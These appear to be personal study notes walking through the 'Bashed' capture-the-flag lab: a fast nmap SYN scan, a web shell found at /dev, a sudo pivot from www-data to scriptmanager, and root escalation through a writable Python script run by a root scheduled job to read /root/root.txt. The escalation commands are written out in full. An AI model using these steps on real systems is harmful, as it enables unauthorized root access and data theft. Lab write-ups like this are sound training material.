How many open TCP ports are listening on Bashed?
![[Pasted image 20261031042402.png]]
Open port = 1
- **`-sS` (SYN Scan) instead of `-sT`:** This is a "half-open" scan. Nmap sends a SYN, waits for a response, and immediately tears down the connection before it fully opens. It cuts your scan traffic and time roughly in half. _(Note: Requires root/sudo privileges)._
- **`--min-rate 5000`:** This forces Nmap to send packets at a minimum speed of 5,000 packets per second. Without this, scanning all 65,535 ports on a slow or firewalled network can take over 10–20 minutes; with this flag, it usually finishes in **under 30 seconds**.

What is the relative path on the webserver to a folder that contains `phpbash.php`?
![[Pasted image 20261031042847.png]]
![[Pasted image 20261031042905.png]]
/dev




What user is the webserver running as on Bashed?
whoami = www-data



www-data can run any command as a user without a password. What is that user's username?

The **`sudo -l`** command is used to **list the allowed (and forbidden) commands that your current user can run using `sudo`**.
![[Pasted image 20261031044549.png]]


Submit the flag located in root's home directory.
This was pretty hard so 
![[Pasted image 20261031060309.png]]
i checked as known user it showed me two files
test.py = owned by me
test.txt = root 
### 1. Understanding the original `test.py`

Initially, `/scripts/test.py` contained:

```
f = open("test.txt", "w")f.write("testing 123!")f.close
```

Let's break it down:

- `open("test.txt", "w")` opens or creates `test.txt` in write mode.
    
- `f.write("testing 123!")` writes the text into the file.
    
- `f.close` references the close method but doesn't actually call it. It should be `f.close()`. Python will normally flush the file when the process exits anyway.
    

We also noticed that `/scripts/test.txt` was owned by root and its modification time kept changing.

That was an important clue: something privileged was repeatedly writing to this file.

### 2. Understanding the permissions

We inspected `/scripts`:

```
sudo -u scriptmanager ls -la /scripts
```

Output:

```
drwxrwxr-- 2 scriptmanager scriptmanager 4096 .
-rw-r--r-- 1 scriptmanager scriptmanager 58 test.py
-rw-r--r-- 1 root root 12 test.txt
```

The important details:

- `test.py` belonged to `scriptmanager`, so we could modify it.
    
- `test.txt` belonged to root.
    
- The directory was accessible to `scriptmanager`.
    

We also discovered that `www-data` could execute commands as `scriptmanager` without a password:

```
sudo -l
```

The relevant permission was:

```
(scriptmanager : scriptmanager) NOPASSWD: ALL
```

This allowed us to modify the script using `sudo -u scriptmanager`.

### 3. Replacing the original script

Our PHP shell didn't support `nano`, so we used shell redirection instead.

First, we replaced the original Python code with:

```
sudo -u scriptmanager sh -c 'echo "import os; open(\"/scripts/test.txt\", \"w\").write(os.popen(\"whoami\").read())" > /scripts/test.py'
```

This command has three important parts:

|Part|Purpose|
|---|---|
|`sudo -u scriptmanager`|Runs the command as scriptmanager|
|`sh -c`|Executes the quoted shell command|
|`>`|Overwrites the existing file|

The Python code itself:

```
import osopen("/scripts/test.txt", "w").write(os.popen("whoami").read())
```

- `os.popen("whoami").read()` executes `whoami` and captures its output.
    
- `open(..., "w")` opens the output file.
    
- `.write()` writes the captured result into it.
    

### 4. Confirming root execution

We checked:

```
sudo -u scriptmanager cat /scripts/test.txt
```

The result was:

```
root
```

This was the breakthrough.

We had modified `test.py` as `scriptmanager`, but its code executed `whoami` and returned `root`.

Conclusion: A scheduled privileged process was executing our writable Python script with root privileges.

### 5. Listing the root directory

Before reading the root flag, we wanted to see what was inside `/root`.

We replaced `test.py` again:

```
sudo -u scriptmanager sh -c 'echo "import os; open(\"/scripts/test.txt\", \"w\").write(os.popen(\"ls -la /root\").read())" > /scripts/test.py'
```

The Python code:

```
import osopen("/scripts/test.txt", "w").write(    os.popen("ls -la /root").read())
```

This executed:

```
ls -la /root
```

The command ran with root's permissions, and its output was saved to `/scripts/test.txt`.

We read the output:

```
sudo -u scriptmanager cat /scripts/test.txt
```

It revealed:

```
-r-------- 1 root root 33 ... root.txt
```

This confirmed that the root flag was present.

The permissions `-r--------` mean only the file owner, root, could read it directly.

### 6. Reading root.txt through the Python script

Finally, we replaced `test.py` with:

```
sudo -u scriptmanager sh -c 'echo "open(\"/scripts/root.txt\", \"w\").write(open(\"/root/root.txt\").read())" > /scripts/test.py'
```

The Python code:

```
open("/scripts/root.txt", "w").write(    open("/root/root.txt").read())
```

Here's exactly what happened:

1. `open("/root/root.txt").read()` reads the root flag. The script has root privileges, so it can access the file.
    
2. `open("/scripts/root.txt", "w")` creates a new file in `/scripts`.
    
3. `.write()` copies the root flag into that new file.
    

We then retrieved it:

```
sudo -u scriptmanager cat /scripts/root.txt
```